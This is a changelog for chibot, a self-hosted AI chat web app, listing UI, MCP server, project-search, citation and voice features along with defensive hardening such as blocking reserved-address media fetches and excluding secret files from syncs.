# Changelog

All notable changes to the codebase are documented in this file. Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/); versioning follows [Semantic Versioning](https://semver.org/)

## [Unreleased]

## [0.26.5] - 2026-12-02

### Security

- **Linked images and media** are no longer fetched from multicast, broadcast, reserved or benchmarking addresses (`224.0.0.0/4`, `240.0.0.0/4`, `198.18.0.0/15`, `192.0.0.0/24`, `ff00::/8`), besides the private and local ones already refused. Some VPN and proxy tools answer every name with a `198.18.x.x` address; with one of those, linked media is now refused.

## [0.26.4] - 2026-12-01

### Changed

- **The Sources list under an answer starts collapsed**, also when the answer has citation chips (it used to open then).

### Fixed

- **Web searches that answer with a numbered list** (title, address, snippet) showed no sources at all; they now appear under **Sources**.
- **Bare reference numbers** such as `[4]`, which some models write instead of a link, are now citation chips that open that search result. A number stays plain text when two searches in the answer gave it to different pages.

## [0.26.3] - 2026-11-28

### Changed

- **Project folders leave out secret and generated files**, when mirrored or uploaded: data and settings files named as secrets (`secrets.yaml`, `credentials.json`, `client_secret_*.json`, service account keys), and lock and minified files. A mirrored project that already has such a file drops it at its next sync; add it by hand to keep it. Files are judged by name only.

## [0.26.2] - 2026-11-26

### Fixed

- **Scrolling up during a streaming answer in Safari** could be undone: if more text arrived before the scroll registered, the view jumped back to the end. Turning the wheel up now stops following at once.
- **Settings on a phone in Safari** opened with the selected tab scrolled out of sight (the first tab was shown instead); it now scrolls to the selected one.
- **A dropped file WebKit can't read as a folder entry** is added from the drop's plain file list instead of being silently ignored.
- Testing: the browser specs run in Firefox and WebKit. Playwright's Firefox gets a temporary home on macOS (macOS 27 otherwise stops it launching); specs that need a fake microphone, camera or Chromium's protocol are skipped where those don't exist, and several that raced or relied on Chromium behaviour are fixed.

### Added

- Testing only: Firefox and WebKit Playwright projects, run with `pnpm test:e2e:all`. `pnpm test:e2e` still runs Chromium alone.

## [0.26.1] - 2026-11-25

### Fixed

- **Chats past the 200th** could be opened only through search: the sidebar stopped at 200. **Show more chats** at the bottom of the list now loads 200 more at a time, in the sidebar, in the archive dialog and on a project's page.
- **A call to a tool that isn't there** (the model still asking for `web_search`, which MCP servers replaced) now gets an error that names the tools it can use, so it carries on with those instead of failing the same way again.
- **Send in the edit box** was greyed out until the text changed. An unchanged message can now be sent (Enter too), which asks again as a new version, for example after a failed answer.

## [0.26.0] - 2026-11-22

### Added

- **A dropped connection is retried before you see it.** When the stream to the model is cut before it has said anything (a reset, a timeout, a server that hangs up), chibot asks again after 0.5 s and then 1.5 s, instead of showing an error with a Retry button. Once the answer has begun, or when the server itself refused the request, nothing is repeated.

### Changed

- Docs only: PLAN.md keeps what is current (goals, decisions, architecture, configuration, the roadmap) and is half as long; the as-built record of Phases 0–10 is in `docs/PHASES.md`. README's Projects bullet is a list, not one 1,200-character line. AGENTS.md says which document owns which kind of change, so a change updates one or two documents instead of four.
- Code only: `chat/turns.ts` (691 lines) is split by job into `turns.ts` (grouping items into turns), `nextStep.ts`, `sources.ts`, `toolSummary.ts`, `toolImages.ts` and `toolJson.ts`. Behavior is unchanged.
- Code only: `ChatService`'s model call is easier to follow: the request's arguments are built by `modelRequest`, and which recovery a failure gets (ask again after a drop, or summarize harder after "too long") is decided by `recoveryFor` in `chat/stream-retry.ts`, with its own tests. Behavior is unchanged.
- Code only: the three largest web components are smaller. `TurnView` keeps its rows of buttons and the interrupted-answer notice in `TurnActions.tsx`; `ChatPage` gets `useAnnouncement`, `usePageTitle` and `useChatMedia`; `Sidebar` gets `BrandMark`, `SidebarProjects`, `SidebarButton` and `useDrawerFocus`. Behavior is unchanged.
- The composer's **+** menu is 280 px wide (it was 384 px, widened by its longest hint); hints wrap, and the camera hint is shorter.

## [0.25.0] - 2026-11-21

### Added

- **Read aloud.** A speaker button under each answer has the browser's own voice read it (code blocks left out, Urdu and Arabic text read in an Urdu voice), and stops on a second click. It uses the Web Speech API, so nothing leaves the browser, and it is hidden where the browser can't speak.
- **When an answer was written.** The model name under an answer has a tooltip with the time ("Written by gpt-5, Today, 9:07 PM").
- **A code icon** before the language name in a code block's header, as ChatGPT's.
- **A greeting with your name.** Give your name in Settings → Personalization and a new chat greets you for the time of day ("Good afternoon, Que") instead of "What's on your mind?". Without a name nothing changes; the model is not told your name.
- **Pick a project on a new chat.** Under the message box, a **Project** button chooses the project the chat starts in, so you don't have to open the project's page first. It is for that chat only, and shows only when you have projects. On a phone it sits just above the composer.
- **Spoken language for voice input** (Settings → Other models → Voice input). Tell the transcription model which language you speak (Urdu, Arabic, English, and more) for the microphone and for audio files; the default still lets it detect the language.
- **Audio files become text.** A recording added to the message (**+** → **Add photos & files**, a paste, or a drop) is transcribed by the transcription model and its text goes into the message box under what you have written, for review, instead of being attached. Up to 25 MB; "Transcribing notes.mp3…" shows while it is read. Without a transcription model a toast says so. The menu and the drop card name audio when the server can transcribe.

### Changed

- **Code blocks are cards**, as ChatGPT's are now: a grey fill (`--surface-muted`) with rounded corners around the language label, the Wrap, Download and Copy buttons, and the code, so code stands apart from the prose. The fold's fade and the hover fills follow the card.
- **The composer's main button is the mic while the box is empty**, as ChatGPT's is voice: a dimmed send arrow did nothing, and the mic is what an empty box wants. Writing (or attaching a file) turns it into Send, with the plain mic beside it. Without a transcription model the dimmed Send stays.
- The reasoning-effort chip has a brain icon, so "Auto" or "Medium" reads as a level of thinking (not shown on a phone, where the row is tight).
- A table no longer has a header bar with a "Table" label: its **Copy table** and **Download CSV** buttons now sit under it, at the right, shown on hover like a message's actions (and always on touch screens).
- A new chat on a phone puts the composer at the bottom of the screen, within reach of the thumb, with the greeting (and "Pick up where you left off") above it; wider screens and a project's page keep the composer centred.

## [0.24.2] - 2026-11-17

### Fixed

- A list a model writes as HTML in a table cell (`<ul><li>…</li></ul>`, or `<ol>`) shows as lines of "• item" (or "1. item") instead of the raw tags, like `<br>` already showed as a line break. Raw HTML is still never rendered; any other tag is still shown as text.

## [0.24.1] - 2026-11-17

### Changed

- The "Ask anything" hint in the message box is dimmer (`--fg-placeholder`, in all four themes), so it reads as a hint and not as text. It keeps 4.5:1 on the box, which the contrast test checks for each theme.

## [0.24.0] - 2026-11-17

### Changed

- Follow-ups have their own switch (`suggestFollowUps`), and the suggestion model is optional: while it is empty they use the model the chat uses, and follow it when you change it (switching them on used to copy the chat's model name into the setting, so it stayed behind). Name a model of your own in Settings → Model → Follow-ups, and empty the box to follow the chat's again. Anyone who already had a suggestion model keeps follow-ups on.

## [0.23.4] - 2026-11-17

### Fixed

- A next-step card a model writes out as text no longer shows its raw JSON while the answer streams: the label and the code block are held back until the answer is done, then the card appears.

## [0.23.3] - 2026-11-17

### Fixed

- A next-step card a model wrote out as text ("Suggest a next step:" and a JSON block at the end of the answer, as `gpt-oss` through Ollama does) is now drawn as the card, and the answer reads without that block, instead of showing the raw JSON. Only that exact shape counts. The tool's instructions also say to make the call through the tool interface and to write nothing of it in the answer.

## [0.23.2] - 2026-11-15

### Fixed

- A page left open and in front now notices chibot going away by itself: it checks the server every 30 s (while visible) as well as when it comes back to the front, so the "Can’t reach chibot" banner shows without a click.
- Sending just as chibot went away no longer shows the same message twice (the banner, and a red note under the thread); the note stays when the banner is not up.

## [0.23.1] - 2026-11-15

### Fixed

- A code block's line numbers stay level with its lines: the `pre` used a smaller default monospace font than its `code`, so each line box grew past 26 px and the numbers drifted further out of step down a long block.
- On a phone, the find bar's field takes a row of its own instead of being squeezed to about 90 px beside the count and three buttons.
- A task list's checkboxes follow the accent colour (they were the browser's grey).

## [0.23.0] - 2026-11-15

### Added

- A banner when chibot's server can't be reached, with **Retry**. The page looks again by itself (every 2 s, slowing to 15 s, not while the tab is hidden); when chibot answers, the banner goes, a "Reconnected" toast shows, and the chat list, projects, settings and the open chat load again. Sending while it is down says so and keeps the message.
- Code blocks in answers have three actions beside Copy code: **Wrap lines** (now one preference for every block, kept per browser, also a switch in Settings → General → Appearance; it used to be per block and forgotten), **Download as file** (`code.ts`, `code.py`, `code.sh`, … from the language, `code.txt` when it is not known) and, for blocks over 30 lines, a **Show all N lines** / **Show less** button under a block folded to 18 lines with a fade. The folded text stays in the page, and find in chat opens a folded block when its current match is inside. A block that appears while the answer streams stays open, so nothing moves under the reader.

### Changed

- The header keeps the model name while chibot can't be reached, instead of "Server unreachable".

## [0.22.1] - 2026-11-15

### Fixed

- The focus ring on the search dialog's box now follows the dialog's rounded top corners; before, its square corners poked out past the curve.

## [0.22.0] - 2026-11-15

### Added

- **Reduce transparency**: a switch in Settings → General → Appearance, starting from the system's `prefers-reduced-transparency`. Inline code and table stripes become solid colours; the dialog scrim stays translucent.
- **Text size**: Settings → General → Appearance has Small (87.5 %), Default, Large (112.5 %) and Extra large (125 %), kept per browser and applied before first paint. The sidebar, dialogs and the Settings tabs now size in `rem`, so they grow with the text.
- An optional **Catppuccin Latte** theme (Settings → General → Theme), a light counterpart of Macchiato that never follows the system. Colours of the palette that fail the contrast checks on its surfaces (muted text, red, code, some accents) are darkened until they pass.
- **Accent colour**: Settings → General → Appearance offers Blue (the default), Violet, Teal, Green, Orange and Pink, kept per browser and applied before first paint. It replaces the send button, switches, citation chips and icon tiles in every theme; each accent's colours are chosen per theme and pass the contrast checks (tokens test for all combinations, axe for all of them).
- An optional **Catppuccin Macchiato** theme: Settings → General → Theme. It is a dark scheme (page `#181926`, blue accent `#8aadf4`, text `#cad3f5`) that replaces the colour tokens only. Its colours pass the same contrast checks as Light and Dark, in the tokens test and in the axe run over every screen.
- Find in chat: a **Find in chat** button in the chat's header opens a small bar (input, "3 of 12", previous / next, close). It highlights every match in the messages and answers (not in closed Thoughts or tool details) with the CSS Custom Highlight API, marks the current one in a stronger colour and scrolls to it; Enter and Shift+Enter step, Esc closes and returns focus to the button. The browser's own Ctrl/Cmd+F is left alone, and nothing leaves the page.
- Message outline: from four messages on, a **Message outline** button in the header opens a menu of your messages, each as one line with its number and the one in view marked. Choosing one scrolls to it.
- A first-run setup card. chibot now starts without an API key or model server (it used to exit with an error), and its new-chat page says what is missing in plain words with `chibot init` and `chibot config set chat.apiKey <key>` to copy, in place of the starter pills. Sending is explained rather than failing (the server also refuses turns, `409`, until a key or server is set), and `GET /api/health` has `configured`. The same card appears under a failed answer when the server said 401 or 403 (the key is refused) or could not be reached (`chibot.error` events now carry `unreachable`); other errors are shown as before.
- A new chat with history shows "Pick up where you left off" under the message box: the three latest chats (with how long ago) and the two latest projects, each a link. The starter pills ("Summarize a page", …) now show only when there is nothing to go back to. Archived, temporary and empty chats are not listed, and the list uses what the sidebar already loaded.

### Changed

- Dragging files over the chat shows an "Add anything" card naming what is accepted (images, PDF, Word, text and code), instead of only a dashed outline. It appears for files only (not dragged text or links) and clears on drop, leave or Escape.

### Fixed

- A switch that is off is easier to see: its white thumb sat on a track at 1.18:1 in the light theme. The off track is now a mid grey (`--switch-track`, 3.45:1 against the thumb), and the tokens test checks the pair in every theme.
- An answer with a next-step card no longer also gets "Ask next" suggestions (and no longer costs the extra request): the card is the offer.
- On a phone, the model name and the context figure under an answer no longer break inside their words ("e2e-" over "model"); the row wraps between items and a long model name is cut with an ellipsis.

## [0.21.0] - 2026-11-15

### Added

- Follow-up suggestions: after an answer, two or three short prompts appear as pills under "Ask next" above the message box, and a click sends one. They are asked for once the answer is saved (`POST /api/conversations/:id/suggestions`), only for an answer just finished, never on reopening a chat, and a failure just shows none. Settings → Model → Follow-ups switches them on (with the chat model, or one you name); off by default.
- Sources from MCP web tools. A search or page-reading tool of an MCP server (its name has `search`, `fetch`, `scrape`, `crawl`, `browse` or `extract` in it) now fills the answer's Sources: results as JSON (Brave's, one to a paragraph, or nested) or as `Title:` / `URL:` / `Description:` lines, and the page a fetch tool was asked for. Other MCP tools' links are not sources.
- Inline citations. When a claim rests on a page, past chat or project file a tool returned, the model ends the sentence with a link whose text is only a number (`[1](https://example.com/page)`); the answer shows it as a numbered chip. Hovering, focusing or tapping the chip opens a card with where the source is from, its title and snippet, and "Open page"; Esc closes it. The number is the source's place in the Sources list (a link to an address that isn't one of the answer's sources stays a plain link), the list is open and shown as cards when the answer has chips, and answers without them look as before. Exports keep the links, so they read as `[1](url)`.
- Tables in answers sit in a rounded box that scrolls sideways on its own (the page never does), with a sticky header row, striped rows and **Copy table** (tab-separated, for pasting into a spreadsheet) and **Download CSV** buttons.
- An answer that fails shows "The answer stopped unexpectedly." with the reason and a **Retry** button in its turn, instead of red text under the chat. Retry answers the same message again as a new version, so nothing is sent twice.
- An answer written with saved memories in its instructions has a small "Memory · 3" chip above it that opens the Memories dialog. It says what was provided (every saved memory is in each turn's instructions), not what the model used. Each response keeps the list as it was (migration 17, `items.memories`), so the chip survives reloads, export, import, branching and later edits or deletions of the memories. Nothing shows when memory is off, in temporary chats, or while nothing is remembered.
- A "Next step" card under the latest answer when it ends by offering one concrete follow-up (for example "turn these into a 16-week plan"): a title, a one-line note and a button that sends the offer as your next message. The model asks for it with a new tool, `suggest_next_step` (Settings → Tools → Answers; off, there is no card), after it has written the answer, and the turn then ends without a closing remark. An answer without an offer looks as before. The card is saved with the answer, so it comes back after a reload, is dropped when you branch or send anything else, and an export of the chat as Markdown keeps it as a "Next step" line.

## [0.20.3] - 2026-11-15

### Fixed

- Tables in answers: a column no longer shrinks to a letter or two wide and breaks words in the middle (the first column of a table with long cells), and `<br>` inside a table cell is a line break instead of the text "<br>". Other raw HTML is still shown as text.

## [0.20.2] - 2026-11-15

### Changed

- Inside, a round of simplifying (nothing changes on screen): the settings store always keeps the tool switches in `config.json`, a tool that asks for only some calls sets its reason as the others do, `McpServers` hands how to reach a server and what it lists to `mcp-connection.ts`, the conversation routes are three files (chats, transfer, turns) and a project's folder routes their own, `start()` is four functions, and PLAN's list of what shipped between phases points to this file. The toast test jumps time instead of waiting 14 seconds.

## [0.20.1] - 2026-11-14

### Changed

- Inside: `useChat` is split into `useChatHistory`, `useAnswerRun` and `useCompaction`, and the message box's logic into `useDrafts`, `useSendMessage` and `useVoiceInput`, with its buttons in `ComposerActions`. Nothing changes on screen.

## [0.20.0] - 2026-11-13

### Added

- **MCP resources**: two tools, List MCP resources and Read MCP resources, let the model see and read what a connected MCP server offers (files, documents, records; text only). They appear only while a connected server has resources, under "MCP resources" in Settings → Tools, and a call to a server set to ask first asks.

## [0.19.0] - 2026-11-13

### Added

- MCP servers, after a look at how OpenCode, Codex, Claude Code and the SDK's own guide handle theirs (see docs/PHASES.md, Phase 10):
  - A server that stops (a crash, a dropped connection) is **started again** after 1, 2, 4, 8 and 16 seconds, with the status in Settings saying when, then given up on; **Reconnect** tries once more.
  - **Timeouts per server**: `startupTimeoutSec` and `toolTimeoutSec` in its entry. A call that reports progress keeps going (up to 30 minutes), where it used to be cut at 60 seconds.
  - **`instructions: true`** in an entry gives the model what the server says about using its tools, cut to 2,000 characters and shown once.
  - **`${VAR:-default}`** fills a missing variable with a default.

### Changed

- The SDK lists a server's tools (following the pages up to its limit, where chibot's own loop had none), and a refresh after the server announced a change keeps the earlier list if it fails.

## [0.18.0] - 2026-11-13

### Added

- Two settings in `config.json` for what only had a variable: `dataDir` (where the database, files and MCP sign-ins are kept; a full path; `CHIBOT_DATA_DIR` still overrides it) and `server.allowOpen` (listen beyond this machine without a token; `CHIBOT_ALLOW_OPEN` and `--allow-open` still work). `chibot config set`, `config path`, `backup` and `restore` know them.

### Removed

- `CHIBOT_MCP_CONFIG`: MCP servers are only read from `mcpServers` in `config.json`. (The e2e tests set up their servers there too.)
- What older versions needed to carry over, which nobody on this setup uses: reading the repo's `.env` (and `chibot init` offering to import it), the standalone `mcp.json` (read when `config.json` has no `mcpServers`, and `chibot init` offering to move it in), a checkout's `<repo>/data` and `<repo>/mcp.json` kept in use while the standard places are empty (with the startup note), and the start-up note about `braveApiKey` in `config.json`. Settings come from flags, the environment and `config.json` only; MCP servers from `config.json`, or the file `CHIBOT_MCP_CONFIG` names. A `config.json` that still has `braveApiKey` is now refused as an unknown key.
- The fallbacks for switches that older versions kept in chibot's database: the `disabledMcpServers` and `askMcpServers` settings, the MCP tools' `<server>__<tool>` entries in `disabledTools`, and the database copy of `disabledTools` that applied until `config.json` had a list. Switches are read from `config.json` only (a stale value left in the database is ignored), and Settings no longer clears the old lists when a switch is used.

### Changed

- An MCP server's entry in `config.json` says `"enabled": false` to be off (on when it is missing or `true`), in place of `"disabled": true`. An entry that still says `disabled` is refused as an unknown key (the standalone `mcp.json` and `config.json` need the rename).

## [0.17.5] - 2026-11-12

### Fixed

- Right-to-left languages (Urdu, Arabic, Hebrew): the message box, your messages, each block of an answer, and chat, project and search titles take their direction from their own text, so such text runs right to left with its bullets and alignment, and English and code stay left to right.

## [0.17.4] - 2026-11-12

### Fixed

- **The answer no longer goes blank for a frame when it is saved.** The turn that replaces the streamed one is a new element, and `content-visibility: auto` (there so that long chats cost what is on screen) skipped it for its first frame, at a guessed height. The newest turn and the one streaming are now always drawn.
- **The chat no longer stops following an answer** about one time in twenty, leaving the last lines just below the view: the brief shrink when the saved turn replaces the streamed one made the browser pull the scroll position up, which was read as the user scrolling up.

## [0.17.3] - 2026-11-12

### Added

- **`chibot` opens the default browser** at its address when it starts from a terminal. `--no-open` stops it; it also stays closed without a terminal (a service, CI, piped output), over SSH, and when a token is set. `pnpm dev` and the tests never open it.

### Fixed

- A model server that is down (Ollama not running) is now one console line, such as `Listing models from http://localhost:11434/v1 failed: can't reach the server (ECONNREFUSED)`, instead of a stack trace. The same goes for the other calls to a model server (titles, voice input, images, search embeddings, deleting uploaded copies); other errors keep their stack.

## [0.17.2] - 2026-11-10

### Added

- **⌘/Ctrl+Shift+M starts and stops dictation**, also while typing in the message box, and is listed in Keyboard shortcuts.

## [0.17.1] - 2026-11-10

### Fixed

- The user's message bubble (and the Search / Image chip in the message box) is ChatGPT's neutral grey (`#303030` with white text in the dark theme, `#f4f4f4` with near-black text in the light one) instead of a saturated navy with bright blue text, which was too dark and too bright against the page.
- The context meter under an answer that used tools showed the input of all its responses added together (115K for a 57K context), because each tool call sends the whole context again. It now shows the last response's input, which is what the next request starts from.

### Changed

- With "Use skills" off, each skill's row is dimmed and its switch can't be changed, since no skill is used then; the switches keep their state for when skills are on again.
- Primary buttons, and the toast, are a softer light grey (`#e8e8e8`) in the dark theme instead of pure white, which glared against the dark cards.
- The "Use skills" switch is the first row of Settings → Tools → Skills, with the skills it controls, instead of in "Your chats and files".
- Skills in Settings → Tools: a switch for each skill, its whole description when opened (one line otherwise), a count in the title, buttons to copy the skills folder's path and to refresh, and a note when skills are left out (more than 50 on, or 100 folders). The model's list of skills gives each description a share of a fixed budget, so many skills cost less per skill (400 characters each for a few, down to 120).
- Several controls in a Settings row (the MCP server buttons) sit together at the right with even gaps, instead of spreading across the row.
- Toasts stand above the message box however tall it grows, and the Settings dialog keeps one height on every tab.
- Sync now, Stop mirroring, Use this folder, Undo and Summarize are icon buttons with tooltips, as the other row actions are.

### Added

- A project's list of files opens and closes from its "Files" heading, which also shows how many there are. It starts closed, so a project with many files doesn't push its instructions and chats out of view.

## [0.17.0] - 2026-11-10

### Added

- **A project's files are shown as a tree** when they come from folders (added, or mirrored): folders open and close, all closed to begin with, each saying how many files it holds and how many failed or are being indexed; **Expand all** / **Collapse all** does every folder at once. A folder that holds only another folder is joined with it (`src/server`).
- **Browse in the Mirror a folder dialog** walks the folders of the machine chibot runs on, lists the files a project can read in each, and fills the path box with the one you choose.

### Changed

- **A mirrored folder skips hidden files and folders**, as a folder upload does: `.git`, `.obsidian`, `.env`, `.DS_Store` and anything else with a name that starts with a dot are no longer taken in or named as left out (the folder you mirror may itself be hidden). More dependency and build folders are skipped too (`vendor`, `bower_components`, `Pods`, `site-packages`, …) and the watcher ignores the same. Links were never followed; Sync now now names them as left out. Files already mirrored from a hidden folder are removed at the next sync.

### Fixed

- **The page loads about 90 kB less JavaScript (17% of the main script, 26 kB gzipped).** Settings' list of MCP server presets was imported from a file that also holds zod, so all of zod was in the browser bundle. The presets now have a file of their own, and a test builds the page and fails if zod gets back in or a script passes 500 kB, which also ends the "chunks are larger than 500 kB" warning on `pnpm build`.
- **Sync now (and the folder watcher) no longer fail for the whole folder over one file that can't be read.** A file with no read permission, or one that vanished mid-sync, stopped the sync with a raw error at the top of the page, kept every file after it (by name) from being synced, and made the watcher stop watching. Now the file is skipped and named, and the rest comes in; files below a folder that won't open stay in the project, not taken for deleted.
- **Sync now says what it left out and why**, next to the button: files of a type projects can't read, over 50 MB, over the limit of 1,000 files, a name taken by a file you added, or no access. Before, it said "The folder has not changed" while files were being passed over without a word. A failed sync is shown there too.
- **The 1,000-file limit of a mirrored folder only keeps new files out.** A file that sorted before the ones already in could push a later one past the limit and have it removed from the project as if deleted.
- A long status in a project's file list (an embedding error, for instance) no longer pushes the files card wider than the page; it is cut with an ellipsis.
- `~someone` is no longer taken as a relative path when mirroring a folder; it asks for the full path.

## [0.16.0] - 2026-11-10

### Added

- 147 questions for the project-search evaluation that a model wrote from the documents, each with the sentence that answers it, checked to be in the file word for word, and `scripts/generate-retrieval-questions.ts` to make such a set for other documents (TESTING.md).

### Changed

- **Project search finds the answer more often.** Files are cut into chunks of about 1,600 characters (were 3,200), a search returns 12 passages (were 6) and `read_project_file` reads 6 parts at a time (were 3), so the model gets about the same amount of text from more places. On 147 questions a model wrote from chibot's own documents, the answer was in the results for 82% (was 71%) with embeddings and 63% (was 54%) by keywords alone. On short notes it made no difference. Files are indexed again at the first start, which means more chunks to embed.
- **The keyword search leaves out English filler** ("how do I…", "what is the…") so the words that carry the question count more: 116 against 104 of those 147 with embeddings. Searching past chats is unchanged.

## [0.15.0] - 2026-11-09

### Added

- **Skills.** Folders with a `SKILL.md` in the [Agent Skills](https://agentskills.io/specification) format, added to the `skills` folder beside `config.json`, are offered to the model by name and description; when a request matches one, the model reads it (and the reference files it names) with a new **Use skills** tool. Settings → Tools lists them, and says why a folder was left out. A skill found elsewhere can be used with a link. chibot cannot run a skill's scripts. Adds the `yaml` package to read the header.
- The project-search evaluation (TESTING.md) also reports the mean reciprocal rank (MRR), which rewards the answer coming earlier in the results; it showed that merging or dropping neighbouring passages doesn't help search, so it was left as it is.
- **A mirrored folder is followed while chibot runs.** When something in the folder changes, the project's files are brought up to date a moment after it settles, indexing only what changed; at startup chibot also catches up with what changed while it was off. An open project page shows the changes within a few seconds. Where watching isn't possible (some network drives), opening the page and **Sync now** still work.

### Changed

- **Switching chibot's own tools on and off is saved in `config.json`**, as a top-level `disabledTools` list, like the MCP servers' switches (the memory switch too). A hand edit applies at once; a list an older version kept in chibot's settings applies until the file has its own.
- Changing the reranking, embedding or transcription model no longer reloads the tool list; only the image model does, since the image tools need it.

## [0.14.0] - 2026-11-09

### Added

- **Reranking for project search** (optional): with a server that has a `/rerank` route (llama.cpp's `llama-server`, vLLM, Jina, Cohere), set `rerank.baseURL` and `rerank.model` (**Settings → Other models → Project search** can change or empty the model). Search then has the reranking model read the 20 best passages next to the question and puts the one that answers it first. If the server fails, search keeps its own order. Its effect on the evaluation set is measured with `RETRIEVAL_RERANK_URL` (TESTING.md); Ollama has no such route.
- **Text before a question and before each file part** (Settings → Other models) for embedding models trained to expect an instruction (nomic-embed-text, embeddinggemma, e5, mxbai-embed-large): **Use what <model> expects** fills them in. On the project-search evaluation they raised the right passage's rank slightly (by a question or two out of about twenty, within the noise of a small test set). Changing the file one embeds the files again.
- **Mirror a folder** in a project: give the path of a folder on this machine and the project's files follow it. New and changed files are indexed, deleted ones removed, and unchanged ones are left alone. It updates when the project page opens and on **Sync now**; files added by hand stay, and **Stop mirroring** keeps the files.
- A larger project-search evaluation (`tests/server/projects/retrieval-docs.test.ts`): 87 questions plus 20 unanswerable ones over a frozen copy of the project docs, scoring first, third and sixth place and how close the best passage is.

### Changed

- **A copy of the database is kept before an upgrade changes it**: `chibot.db.before-upgrade` beside `chibot.db` (private to you, replaced by the next upgrade's), and startup says where it is.
- **Chats open faster as history grows.** The database gained an index on a chat's items (opening a chat took 25 ms at 200,000 items, now 0.08 ms) and one for project files, and runs in WAL mode, which makes the many small writes of a streaming answer about three times cheaper. Existing databases get the indexes on the next start; `chibot.db-wal` and `-shm` files now appear beside `chibot.db` while chibot runs.
- **Reasoning effort has one list of levels**, in the composer and in Settings → Model: Auto, then Minimal to Max, each with a hint. The composer's Fast and Thinking modes (low and high under other names) and the model menu's Reasoning effort sub-menu, and the effort shown after the model name, are gone. **None** is no longer offered (a saved `none` still works and shows until you change it).

### Fixed

- The switches of an MCP server in Settings → Tools (on or off, **Ask before using its tools**, and each tool) are written to the server's entry in the config file (`"disabled": true`, `"ask": true`, `"disabledTools": ["…"]`), not to chibot's database, so `config.json` shows them and editing them there works. Only what differs from the default is written. A switch an older version kept in the settings still applies to a server whose entry has no value of its own, and is cleared the first time you use that switch. Editing a server leaves its switches alone, and changing only a switch no longer reconnects the server on Reload.

## [0.13.3] - 2026-11-07

### Added

- When an answer finishes, fails or waits for a tool's approval while chibot is in a background tab, the page title gets a "•" until you are back; Settings → General → **Notify me about finished answers** also raises a browser notification (off until you turn it on and the browser agrees).
- A page left open while chibot was updated says so: "chibot was updated. Reload to use the new version." with a Reload button, checked whenever the page comes back to the front (the health check now reports which build of the web app is served).
- **Branch in new chat** under an answer copies the chat up to the end of that turn into a new chat (titled "Branch · …", in the same project), to try another direction without touching the original. The summaries that apply and the pictures and files the copied messages use come along, so deleting either chat leaves the other whole. Not offered in a temporary chat.

### Changed

- Dev tools: `pnpm seed:perf` fills a scratch data folder with many chats and one very long chat, and `pnpm measure:chat` times opening it, scrolling and typing; the numbers (a 500-turn chat with 10 MB of tool results opens in about a third of a second) are in TESTING.md.
- Docs only: AGENTS.md (read into every session) is 70 lines shorter: "Adding a tool" and "Testing" moved to [TOOLS.md](TOOLS.md) and [TESTING.md](TESTING.md), which it points to.
- chibot refuses to start when `server.host` is beyond this machine and no token is set (it only warned before): anyone who could reach it would spend your API key and, in Settings, add MCP servers that run commands. `chibot --allow-open` (or `CHIBOT_ALLOW_OPEN=1`) starts it anyway, for a firewall or proxy that already restricts who can reach it.

### Fixed

- A page left open across a rebuild no longer breaks when a part of the app that loads on demand (the Markdown renderer) is gone: it reloads once for the new build (drafts are kept), and a message still shows as plain text if the renderer can't load at all.
- One message that fails to draw no longer takes the page with it: it shows "This message could not be displayed" with Try again, and a failure of the whole page shows a Reload button instead of a blank window.
- A chat containing an item the page can't read (for example an import from elsewhere) now says "This chat could not be displayed: …" instead of staying blank.
- The start-up line that tells you to open chibot with `?token=` no longer says the token is "from .env" (it is in `config.json` or `CHIBOT_TOKEN`).
- Settings → Model reads the context window of an Ollama model that is loaded (`/api/ps`), which is what it actually runs with and differs by machine, not only a `num_ctx` set in the model; **Use N** then offers it. When that is below your Context window setting, the row says the server would cut the start of long chats without a word.
- `pnpm dev` no longer fails with "address already in use" when `PORT` is set in the environment (a tool that starts the dev server for Vite's port sets it): the API always runs on port 3000 in development.

## [0.13.2] - 2026-11-07

### Changed

- Code only: `ChatPage.tsx` is split into a top bar, a greeting, hooks for following the answer and for dropped files, and a tool-options helper; the fitting of a request to the context window moved out of `ChatService` into `chat/context-fit.ts`. Nothing they do has changed.
- Projects: the file card's Add note, Add files and Add folder, and the instructions card's Edit and Suggest from files, are icon buttons with tooltips like Settings'.
- Tooltips: every control with a `title` shows a styled tooltip after about a third of a second (the browser's waits a second, and shows nothing on keyboard focus), also on keyboard focus, above dialogs and never cut off by a scrolling panel.
- Settings: a row's actions (import, manage archived chats and memories, copy the backup command, add, reload, sign in and out, reconnect, edit and remove an MCP server, reset a model) are round icon buttons with tooltips, and every button in dialogs now has hover and pressed states.

### Fixed

- The Add and Edit MCP server dialog fitted badly in a short window (its buttons were out of sight below the fields). The fields now scroll and the buttons stay in view; name and kind, and command and folder, sit side by side.
- Toasts raised inside a dialog (copying the backup command or importing a chat in Settings, restoring in Archived chats) were hidden behind the dialog's backdrop. They are now in the top layer, above it, and look like an inverted pill with an icon (confirmation, failure or note) instead of a bordered card.

## [0.13.1] - 2026-11-07

### Added

- **Settings → Tools → Add server** adds, edits and removes MCP servers without editing the config file, with presets (web pages, Brave search, files in a folder). Keys in the environment and header rows are kept in the file and never shown again; it works only while chibot listens on this machine or `CHIBOT_TOKEN` is set.
- `chibot backup [folder]` and `chibot restore <folder> [--replace]` copy all chats, files, memories and projects to a folder and back (no keys or sign-ins included); Settings → Data shows the command.
- Select text in the chat and click **Quote** to add it to the message box as a quote.
- **+** → **Take a photo** attaches a picture from the device's camera: a preview opens, and nothing is captured until you click the shutter.

### Changed

- **Compact now** under the latest answer is an icon with a tooltip, like Copy and Regenerate, instead of a text link.

### Fixed

- A server that reports "the request is too long" inside the answer stream (a `response.failed` or `error` event before any text arrived) now gets the same recovery as one that refuses the request: the start of the chat is summarized harder and the request is sent once more. Once text has streamed, the error is shown as before.
- After **Undo** of a summary, the context size is estimated until the next answer reports one, instead of trusting a reading taken with the summary in place (it read low and could skip a needed summary).
- Importing a chat whose tool result is a list of parts instead of text is refused: chibot's tools answer in text, and context pruning relies on it.
- Closing a dialog opened inside Settings (a confirmation, the MCP server form) no longer also closes Settings.
- Long-chat summaries, from a review of the code: a usage reported before a summary was written no longer makes the next message summarize again (the kept messages carried the old, larger reading); the summary's own size counts in the estimate when no usage is known (it was counted as one token); a summary cut inside a long turn shows its divider and **Undo** (it was invisible); **Compact now** is offered in a chat with one long turn; two summaries of one chat can no longer be written at once; a trailing full stop on a link no longer marks a summary as having lost it.
- The summary request that shares the chat's prefix is sent only when it fits the context window (a server that cuts the front of an over-long input, such as Ollama, would summarize the wrong part), and it uses the chat's own, already shortened, input so the prefix matches.
- Only an error that says the request is too long (not any 400 mentioning "token" or "context") compacts and retries; such an error is no longer retried first without the optional request features.
